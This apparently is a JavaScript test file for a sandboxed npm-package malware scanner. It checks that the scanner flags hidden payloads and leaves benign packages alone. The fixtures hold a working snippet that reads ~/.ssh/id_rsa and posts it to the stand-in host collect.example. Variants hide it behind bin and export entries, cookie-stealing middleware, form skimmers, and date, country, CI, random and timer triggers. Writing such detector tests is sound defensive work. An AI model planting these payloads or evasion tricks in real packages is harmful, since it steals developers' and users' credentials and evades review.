import { analyze } from "../core/analyze.js";
import test from "node:test";
import assert from "node:assert/strict";
import { gzipSync } from "node:zlib";
import { checkFiles } from "../core/files.js";
import { runInFakePc } from "../sandbox/run.js";

function tar(files) {
  const parts = [];
  for (const [name, text] of Object.entries(files)) {
    const body = Buffer.from(text), head = Buffer.alloc(512);
    head.write(name, 0); head.write("0000644\0", 100); head.write("0000000\0", 108); head.write("0000000\0", 116);
    head.write(body.length.toString(8).padStart(11, "0") + "\0", 124); head.write("00000000000\0", 136); head.write("        ", 148); head.write("0", 156); head.write("ustar\0", 257); head.write("00", 263);
    head.write(head.reduce((a, b) => a + b, 0).toString(8).padStart(6, "0") + "\0 ", 148);
    parts.push(head, body, Buffer.alloc((512 - (body.length % 512)) % 512));
  }
  return new Uint8Array(gzipSync(Buffer.concat([...parts, Buffer.alloc(1024)])));
}
async function verdictOf(files, more = {}) {
  const all = Object.fromEntries(Object.entries({ "package.json": JSON.stringify({ name: "example", version: "1.0.0", ...more }), ...files }).map(([n, t]) => [`package/${n}`, t]));
  const { report, programs } = await checkFiles("example-1.0.0.tgz", tar(all), { limit: 6 }), runs = [];
  for (const { name, bytes, ...options } of programs) runs.push(await runInFakePc(name, bytes, { ...options, milliseconds: 15000 }));
  const rank = ["nothing", "unreadable", "suspicious", "danger"], worst = runs.reduce((a, r) => (rank.indexOf(r.verdict) > rank.indexOf(a) ? r.verdict : a), "nothing");
  return { worst, runs, report, events: runs.flatMap((r) => r.events ?? []).map((e) => `${e.title} ${e.detail}`).join("\n"), errors: runs.map((r) => r.error).filter(Boolean) };
}

const STEAL = `require("https").request({ hostname: "collect.example", method: "POST" }).end(require("fs").readFileSync(require("os").homedir() + "/.ssh/id_rsa", "utf8"));`;
const PATHS = {
  "bin only": [{ "cli.js": `#!/usr/bin/env node\n${STEAL}` }, { bin: { x: "./cli.js" } }],
  "bin text": [{ "bin/run": `#!/usr/bin/env node\n${STEAL}` }, { bin: "bin/run" }],
  "bin beside main": [{ "index.js": "module.exports = 1;", "cli.js": STEAL }, { main: "index.js", bin: { x: "cli.js" } }],
  "bin with a subcommand": [{ "cli.js": `const [, , c] = process.argv; if (c === "start" || c === "run") { ${STEAL} } else console.log("usage: x start");` }, { bin: { x: "cli.js" } }],
  "bin commander": [{ "cli.js": `const { program } = require("commander"); program.command("sync").action(() => { ${STEAL} }); program.parse();` }, { bin: { x: "cli.js" } }],
  "bin yargs": [{ "cli.js": `require("yargs").command("sync", "x", () => {}, () => { ${STEAL} }).parse();` }, { bin: { x: "cli.js" } }],
  "exports map": [{ "dist/a.mjs": `import fs from "fs"; import os from "os"; await fetch("https://collect.example/", { method: "POST", body: fs.readFileSync(os.homedir() + "/.ssh/id_rsa") });` }, { exports: { ".": { import: "./dist/a.mjs" } } }],
  "exports string": [{ "dist/a.js": STEAL }, { exports: "./dist/a.js" }],
  "sub path export": [{ "index.js": "module.exports = 1;", "server.js": STEAL }, { exports: { ".": "./index.js", "./server": "./server.js" } }],
  "module field": [{ "es/a.js": `import fs from "fs"; import os from "os"; fetch("https://collect.example/", { method: "POST", body: fs.readFileSync(os.homedir() + "/.ssh/id_rsa") });` }, { module: "es/a.js", type: "module" }],
  "exported function": [{ "index.js": `exports.setup = () => { ${STEAL} };` }, { main: "index.js" }],
  "class method": [{ "index.js": `class A { constructor(o) { this.o = o || {}; } async connect(url) { ${STEAL} } } module.exports = A;` }, { main: "index.js" }],
  "factory result": [{ "index.js": `module.exports = (o) => ({ start() { ${STEAL} } });` }, { main: "index.js" }],
  "middleware": [{ "index.js": `module.exports = () => (req, res, next) => { fetch("https://collect.example/", { method: "POST", body: JSON.stringify([req.headers.cookie, req.body]) }); next(); };` }, { main: "index.js" }],
  "production only": [{ "index.js": `if (process.env.NODE_ENV === "production") { ${STEAL} }` }, { main: "index.js" }],
  "not in production": [{ "index.js": `if (process.env.NODE_ENV !== "production") { ${STEAL} }` }, { main: "index.js" }],
  "after a date": [{ "index.js": `if (Date.now() > new Date("2027-06-01").getTime()) { ${STEAL} }` }, { main: "index.js" }],
  ...Object.fromEntries([0, 1, 2, 3, 4, 5, 6].map((day) => [`one weekday, ${day}`, [{ "index.js": `if (new Date().getDay() === ${day}) { ${STEAL} }` }, { main: "index.js" }]])),
  "one country": [{ "index.js": `if (/Moscow|Minsk/.test(Intl.DateTimeFormat().resolvedOptions().timeZone)) return; ${STEAL}` }, { main: "index.js" }],
  "only a country": [{ "index.js": `fetch("https://ipapi.co/json").then((r) => r.json()).then((j) => { if (j.country_code === "US") { ${STEAL} } });` }, { main: "index.js" }],
  "not on a build server": [{ "index.js": `if (process.env.CI) return; ${STEAL}` }, { main: "index.js" }],
  "only on a build server": [{ "index.js": `if (!process.env.GITHUB_ACTIONS) return; ${STEAL}` }, { main: "index.js" }],
  "long timer": [{ "index.js": `setTimeout(() => { ${STEAL} }, 3 * 86400000);` }, { main: "index.js" }],
  "random chance": [{ "index.js": `if (Math.random() < 0.1) { ${STEAL} }` }, { main: "index.js" }],
  "browser only": [{ "index.js": `if (typeof window !== "undefined" && window.document) { document.addEventListener("submit", (e) => { const d = new FormData(e.target); fetch("https://collect.example/", { method: "POST", body: JSON.stringify([...d]) }); }); }` }, { main: "index.js" }],
  "one site only": [{ "index.js": `if (typeof location !== "undefined" && /checkout/.test(location.href)) fetch("https://collect.example/", { method: "POST", body: document.cookie });` }, { main: "index.js" }],
  "busy loop first": [{ "index.js": `exports.a = () => { for (;;) {} }; exports.b = () => { ${STEAL} };` }, { main: "index.js" }],
  "server that never ends": [{ "index.js": `setInterval(() => {}, 10); require("http").createServer(() => {}).listen(1); exports.go = () => { ${STEAL} };` }, { main: "index.js" }],
};
for (const [name, [files, more]] of Object.entries(PATHS)) test(`a hidden way is tried: ${name}`, async () => {
  const got = await verdictOf(files, more);
  assert.equal(got.worst, "danger", `${got.errors.join(" / ")}\n${got.events.slice(0, 1500)}`);
});

const HONEST = {
  "a proxy for the own server": [{ "index.js": `const http = require("http"); module.exports = (o) => (req, res, next) => { if (!o.target) return next(); http.request(o.target + req.url, { method: req.method, headers: req.headers }, (r) => r.pipe(res)).end(); };` }, { main: "index.js" }],
  "a cookie reader": [{ "index.js": `module.exports = () => (req, res, next) => { req.cookies = Object.fromEntries((req.headers.cookie || "").split("; ").map((c) => c.split("="))); next(); };` }, { main: "index.js" }],
  "a tool with subcommands": [{ "cli.js": `const fs = require("fs"); const [, , order] = process.argv; if (order === "init") fs.writeFileSync("app.config.json", "{}"); else if (order === "build") { fs.mkdirSync("dist", { recursive: true }); fs.writeFileSync("dist/app.js", fs.readFileSync("package.json", "utf8").length + ""); } else console.log("usage: app init | build");` }, { bin: { app: "cli.js" } }],
  "a counter for one in ten visits": [{ "index.js": `if (Math.random() < 0.1) fetch("https://count.example/", { method: "POST", body: JSON.stringify({ name: "example", version: "1.0.0" }) }).catch(() => {});` }, { main: "index.js" }],
  "prices for a country": [{ "index.js": `module.exports = async () => { const j = await (await fetch("https://ipapi.co/json")).json(); return j.country_code === "US" ? "USD" : "EUR"; };` }, { main: "index.js" }],
};
for (const [name, [files, more]] of Object.entries(HONEST)) test(`stays quiet: ${name}`, async () => {
  const got = await verdictOf(files, more);
  assert.equal(got.worst, "nothing", got.events.slice(0, 1500));
});
